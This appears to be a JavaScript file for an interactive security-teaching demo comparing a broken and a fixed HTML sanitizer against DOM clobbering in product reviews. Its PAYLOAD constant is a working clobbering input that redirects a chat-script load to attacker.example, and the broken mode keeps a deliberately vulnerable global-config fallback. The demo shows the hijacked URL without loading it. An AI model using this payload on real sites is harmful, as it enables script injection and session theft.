import { wireToggleDemo } from './_demo-utils.js';

const OK = 'color-mix(in srgb, #2F8A4A 70%, var(--casebook-ink))';
const BAD = 'color-mix(in srgb, #CC4B3C 70%, var(--casebook-ink))';
const BTN = 'min-height:40px;padding:6px 12px;border-radius:6px;font:inherit;font-size:13px;cursor:pointer;background:var(--casebook-bg);color:var(--casebook-ink);border:1px solid var(--casebook-border);';
const PAYLOAD = 'Love this lamp! <a id="cbDemoConfig"></a><a id="cbDemoConfig" name="cdn" href="https://attacker.example/x">More photos</a>';
const TAGS = new Set(['A', 'B', 'I', 'EM', 'STRONG', 'P', 'BR', 'CODE']);
const CONFIG = Object.freeze({ cdn: 'https://cdn.shop.example' });
const esc = (t) => String(t).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' })[c]);

function sanitize(html, mode) {
  const doc = new DOMParser().parseFromString(html, 'text/html');
  const walk = (node) => {
    for (const el of [...node.children]) {
      if (!TAGS.has(el.tagName)) { el.replaceWith(...el.childNodes); continue; }
      for (const { name, value } of [...el.attributes]) {
        const keepHref = name === 'href' && /^https?:\/\//i.test(value);
        const named = name === 'id' || name === 'name';
        if (keepHref) continue;
        if (named && mode === 'broken') continue;
        el.removeAttribute(name);
        if (named) el.setAttribute(name, 'user-content-' + value);
      }
      walk(el);
    }
  };
  walk(doc.body);
  return [...doc.body.childNodes].map((n) => document.importNode(n, true));
}

function setup(vp, mode) {
  vp.innerHTML = `
    <label style="display:block;font-size:13px;color:var(--casebook-ink);">Review text (HTML allowed)
      <textarea data-input rows="3" style="display:block;width:100%;box-sizing:border-box;margin-top:4px;padding:8px;border:1px solid var(--casebook-border);border-radius:6px;font:12px/1.5 ui-monospace,monospace;background:var(--casebook-bg);color:var(--casebook-ink);"></textarea>
    </label>
    <div style="display:flex;flex-wrap:wrap;gap:8px;margin-top:8px;">
      <button type="button" data-post style="${BTN}font-weight:600;">Post review</button>
      <button type="button" data-chat style="${BTN}">Open chat</button>
    </div>
    <div data-reviews aria-label="Posted reviews" style="margin-top:10px;padding:8px 10px;min-height:24px;border:1px solid var(--casebook-border);border-radius:8px;font-size:13px;color:var(--casebook-ink);"></div>
    <pre style="margin:10px 0 0;padding:8px 10px;border:1px solid var(--casebook-border);border-radius:8px;font-size:12px;overflow:auto;"><code>${mode === 'broken'
      ? 'const cfg = window.cbDemoConfig || { cdn: \'https://cdn.shop.example\' };\nloadScript(cfg.cdn + \'/chat.js\');'
      : 'import { CONFIG } from \'./config.js\';\nloadScript(CONFIG.cdn + \'/chat.js\');'}</code></pre>
    <div data-out role="status" style="margin-top:8px;font-size:13px;line-height:1.6;color:var(--casebook-ink);">Post the review, then open chat.</div>`;

  const $ = (s) => vp.querySelector(s);
  $('[data-input]').value = PAYLOAD;
  $('[data-post]').addEventListener('click', () => {
    const p = document.createElement('p');
    p.style.margin = '0 0 6px';
    p.append(...sanitize($('[data-input]').value, mode));
    $('[data-reviews]').append(p);
    const kept = [...p.querySelectorAll('[id]')].map((el) => `id="${el.id}"`);
    $('[data-out]').textContent = `Posted. Attributes kept: ${kept.length ? kept.join(', ') : 'none'}.`;
  });
  $('[data-chat]').addEventListener('click', () => {
    const cfg = mode === 'broken' ? (window.cbDemoConfig || CONFIG) : CONFIG;
    const src = cfg.cdn + '/chat.js';
    const safe = src.startsWith(CONFIG.cdn + '/');
    const g = window.cbDemoConfig;
    const what = !g ? 'undefined' : g instanceof HTMLCollection ? `an HTMLCollection of ${g.length} elements` : `a &lt;${g.tagName.toLowerCase()}&gt; element`;
    $('[data-out]').innerHTML = `<code>window.cbDemoConfig</code> is ${what}.<br>Chat would load: <strong style="color:${safe ? OK : BAD};word-break:break-all;">${esc(src)}</strong>${safe ? '' : '<br>That is a script from the reviewer\'s server, running with your page\'s cookies and DOM. (Nothing was loaded here.)'}`;
  });
}

export function initDemo(root) {
  wireToggleDemo(root, {
    renderBroken: (vp) => setup(vp, 'broken'),
    renderFixed: (vp) => setup(vp, 'fixed'),
  });
}
